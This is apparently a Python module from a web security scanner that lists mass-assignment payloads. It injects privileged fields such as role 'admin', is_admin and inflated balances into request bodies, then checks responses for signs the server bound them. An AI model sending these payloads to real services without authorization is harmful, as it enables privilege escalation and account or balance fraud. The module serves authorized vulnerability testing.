"""Mass assignment / auto-binding payloads.

We add privileged fields the client should never control to a request body and
look for evidence the server bound them: the field echoed back as set, or a
privilege/state flip in the response. High value against REST/JSON APIs and
ORM-backed endpoints (Rails, Django, Mongoose, Sequelize, Laravel).
"""

# Privileged fields → the value we try to smuggle in.
PRIVILEGED_FIELDS = {
    "role": "admin",
    "is_admin": True,
    "isAdmin": True,
    "admin": True,
    "is_superuser": True,
    "superuser": True,
    "verified": True,
    "email_verified": True,
    "account_type": "admin",
    "privilege": "admin",
    "status": "active",
    "approved": True,
    "balance": 999999,
    "credits": 999999,
    "is_active": True,
}

# If the response echoes any of these as the value we set, it likely bound.
def accepted_signatures(field: str, value) -> list:
    v = str(value).lower()
    f = field.lower()
    return [
        f'"{f}":{str(value).lower()}',        # JSON bool/number
        f'"{f}": {str(value).lower()}',
        f'"{f}":"{v}"',                        # JSON string
        f'"{f}": "{v}"',
        f"{f}={v}",                            # form echo
    ]
